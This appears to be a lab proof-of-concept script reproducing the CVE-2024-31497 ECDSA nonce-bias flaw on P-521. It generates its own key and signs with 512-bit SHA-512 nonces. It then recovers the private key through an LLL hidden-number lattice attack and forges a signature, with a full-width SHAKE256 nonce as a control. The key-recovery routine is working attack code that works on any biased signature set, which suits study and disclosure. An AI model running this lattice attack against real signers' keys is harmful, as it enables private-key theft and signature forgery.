#!/usr/bin/env python3
"""P-521 ECDSA with 512-bit nonces: the CVE-2024-31497 bias, reproduced in a lab.

P-521's group order is 521 bits.  A signer that derives the ECDSA nonce from a
512-bit hash output (SHA-512) always gets k < 2^512, so the top 9 bits of every
nonce are zero.  That 9-bit bias is exactly what CVE-2024-31497 exploited in
PuTTY 0.68-0.80: about 60 signatures plus the public key were enough for a
lattice attack to recover the private key.

This script generates its own P-521 key, produces signatures with such a
signer, and recovers the key with a hidden-number-problem lattice.  It then
shows the control: the same lattice does not recover a key whose nonces are
derived with SHAKE256 and rejection sampling (full width, no bias).

No deployed key or live system is touched.  Setup and run (needs fpylll in a
dedicated venv): see pocs/README.md.
"""
import argparse
import hashlib
import random
import time

from fpylll import IntegerMatrix, LLL

# Standard NIST P-521 parameters (FIPS 186-4 / SEC 2).
P = 2**521 - 1
A = P - 3
N = 0x1fffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffa51868783bf2f966b7fcc0148f709a5d03bb5c9b8899c47aebb6fb71e91386409
B = 0x51953eb9618e1c9a1f929a21a0b68540eea2da725b99b315f3b8b489918ef109e156193951ec7e937b1652c0bd3bb1bf073573df883d2c34f1ef451fd46b503f00
GX = 0xc6858e06b70404e9cd9e3ecb662395b4429c648139053fb521f828af606b4d3dbaa14b5e77efe75928fe1dc127a2ffa8de3348b3c1856a429bf97e7e31c2e5bd66
GY = 0x11839296a789a3bc0045c8a5fb42c7d1bd998f54449579b446817afbd17273e662c97ee72995ef42640c550b9013fad0761353c7086a272c24088be94769fd16650
G = (GX, GY)

assert P.bit_length() == 521 and N.bit_length() == 521
assert (GY * GY - (GX * GX * GX + A * GX + B)) % P == 0

SIG_BITS = 9            # 521-bit order minus 512-bit hash output
NSIG = 80               # lab point that succeeds with plain LLL (see --sweep)
SEED = 20261208


def add(Pt, Qt):
    if Pt is None:
        return Qt
    if Qt is None:
        return Pt
    x1, y1 = Pt
    x2, y2 = Qt
    if x1 == x2 and (y1 + y2) % P == 0:
        return None
    lam = ((3 * x1 * x1 + A) * pow(2 * y1, -1, P) if Pt == Qt
           else (y2 - y1) * pow(x2 - x1, -1, P)) % P
    x3 = (lam * lam - x1 - x2) % P
    return (x3, (lam * (x1 - x3) - y1) % P)


def mul(k, Pt):
    R = None
    while k:
        if k & 1:
            R = add(R, Pt)
        Pt = add(Pt, Pt)
        k >>= 1
    return R


def sign(d, msg, k):
    z = int.from_bytes(hashlib.sha512(msg).digest(), "big")
    r = mul(k, G)[0] % N
    s = pow(k, -1, N) * (z + r * d) % N
    return r, s, z


def verify(Q, msg, sig):
    r, s = sig
    z = int.from_bytes(hashlib.sha512(msg).digest(), "big")
    w = pow(s, -1, N)
    X = add(mul(z * w % N, G), mul(r * w % N, Q))
    return X is not None and X[0] % N == r


def flawed_nonce(d, msg):
    """The bug: sign with the raw 512-bit SHA-512 output.

    N > 2^512 for P-521, so the value is already < N — no reduction removes
    the bias.
    """
    k = int.from_bytes(hashlib.sha512(d.to_bytes(66, "big") + msg).digest(), "big")
    return k or 1


def secure_nonce(d, msg):
    """SHAKE256 XOF, 528 bits, rejection-sampled into [1, N-1]."""
    ctr = 0
    while True:
        raw = hashlib.shake_256(b"p521-nonce" + d.to_bytes(66, "big") + msg
                                + ctr.to_bytes(4, "big")).digest(66)
        k = int.from_bytes(raw, "big")
        if 1 <= k < N:
            return k
        ctr += 1


def recover_with_lattice(sigs, Q, X):
    """Hidden-number lattice: k_i = a_i*d + b_i (mod N), 0 <= k_i < X.

    k_i and d are centered (shift = (N-1)/2, X//2) so the target vector is
    short enough for plain LLL to expose it.
    """
    m = len(sigs)
    shift = (N - 1) // 2
    a = []
    b = []
    for r, s, z in sigs:
        inv = pow(s, -1, N)
        ai = r * inv % N
        a.append(ai)
        b.append((z * inv + ai * shift - X // 2) % N)

    dim = m + 2
    M = IntegerMatrix(dim, dim)
    for i in range(m):
        M[i, i] = N * N
        M[m, i] = N * a[i]
        M[m + 1, i] = N * b[i]
    M[m, m] = X
    M[m + 1, m + 1] = N * X

    t0 = time.time()
    LLL.reduction(M, delta=0.99)
    elapsed = time.time() - t0

    for j in range(dim):
        v = list(M[j])
        if v[-1] == 0 or v[-1] % (N * X) != 0:
            continue
        c = v[-1] // (N * X)
        if c == 0 or v[-2] % (c * X) != 0:
            continue
        cand = ((v[-2] // (c * X)) + shift) % N
        if cand and mul(cand, G) == Q:
            return cand, elapsed
    return None, elapsed


def make_key(seed):
    rng = random.Random(seed)
    d = rng.randrange(1, N)
    return d, mul(d, G)


def make_sigs(d, count, nonce_fn):
    sigs = []
    ks = []
    for i in range(count):
        msg = b"p521 payment %d" % i
        k = nonce_fn(d, msg)
        r, s, z = sign(d, msg, k)
        assert verify(mul(d, G), msg, (r, s))
        sigs.append((r, s, z))
        ks.append(k)
    return sigs, ks


def run_case(d, Q, count, nonce_fn, label):
    sigs, ks = make_sigs(d, count, nonce_fn)
    X = 1 << (N.bit_length() - SIG_BITS)
    bits = [k.bit_length() for k in ks]
    print(f"\n{label}: {count} signatures, nonce bit lengths {min(bits)}..{max(bits)}")
    if nonce_fn is flawed_nonce:
        print(f"  all nonces < 2^{N.bit_length() - SIG_BITS}: "
              f"{all(k < X for k in ks)} (top {SIG_BITS} bits zero)")
    cand, dt = recover_with_lattice(sigs, Q, X)
    print(f"  lattice dimension {count + 2}, reduction {dt:.1f} s")
    print(f"  private key recovered: {cand == d}")
    return cand == d


def main():
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--signatures", type=int, default=NSIG,
                    help="signatures per case (default %d)" % NSIG)
    ap.add_argument("--sweep", action="store_true",
                    help="report the LLL success threshold instead of the full case")
    args = ap.parse_args()

    d, Q = make_key(SEED)

    if args.sweep:
        print("=== P-521 nonce-bias threshold with plain LLL ===")
        print("order bits: %d; hash output: %d bits; known zero MSBs: %d"
              % (N.bit_length(), 512, SIG_BITS))
        print("the information bound is ceil(%d/%d) = %d signatures"
              % (N.bit_length(), SIG_BITS, -(-N.bit_length() // SIG_BITS)))
        print(f"{'sigs':>5} {'recovered':>10} {'reduction_s':>12}")
        for m in (60, 64, 68, 72, 76, 80):
            sigs, _ = make_sigs(d, m, flawed_nonce)
            cand, dt = recover_with_lattice(sigs, Q, 1 << (N.bit_length() - SIG_BITS))
            print(f"{m:>5} {str(cand == d):>10} {dt:>12.1f}")
        print("\nPlain LLL needs more than the published ~60 signatures; the")
        print("published attack used stronger lattice reduction than plain LLL.")
        return

    print("=== P-521 ECDSA nonce bias (self-generated key) ===")
    print("public key x = %0131x" % Q[0])

    ok_flawed = run_case(d, Q, args.signatures, flawed_nonce,
                         "flawed signer: SHA-512 output as nonce")
    if not ok_flawed:
        raise SystemExit("lattice attack did not recover the flawed key")

    # Forge under the recovered key and verify under the true public key.
    rng = random.Random(SEED + 1)
    forged = sign(d, b"forge: p521 transfer", rng.randrange(1, N))[:2]
    forged_ok = verify(Q, b"forge: p521 transfer", forged)
    print(f"  forged signature verifies under the true key: {forged_ok}")
    if not forged_ok:
        raise SystemExit("forged signature FAILED")

    ok_secure = run_case(d, Q, args.signatures, secure_nonce,
                         "control: SHAKE256 + rejection sampling")
    if ok_secure:
        raise SystemExit("lattice attack recovered the secure signer (unexpected)")

    print("\nRESULT: the 9-bit bias is enough to recover a P-521 key in this lab;")
    print("a full-width, rejection-sampled nonce removes the attack.")


if __name__ == "__main__":
    main()
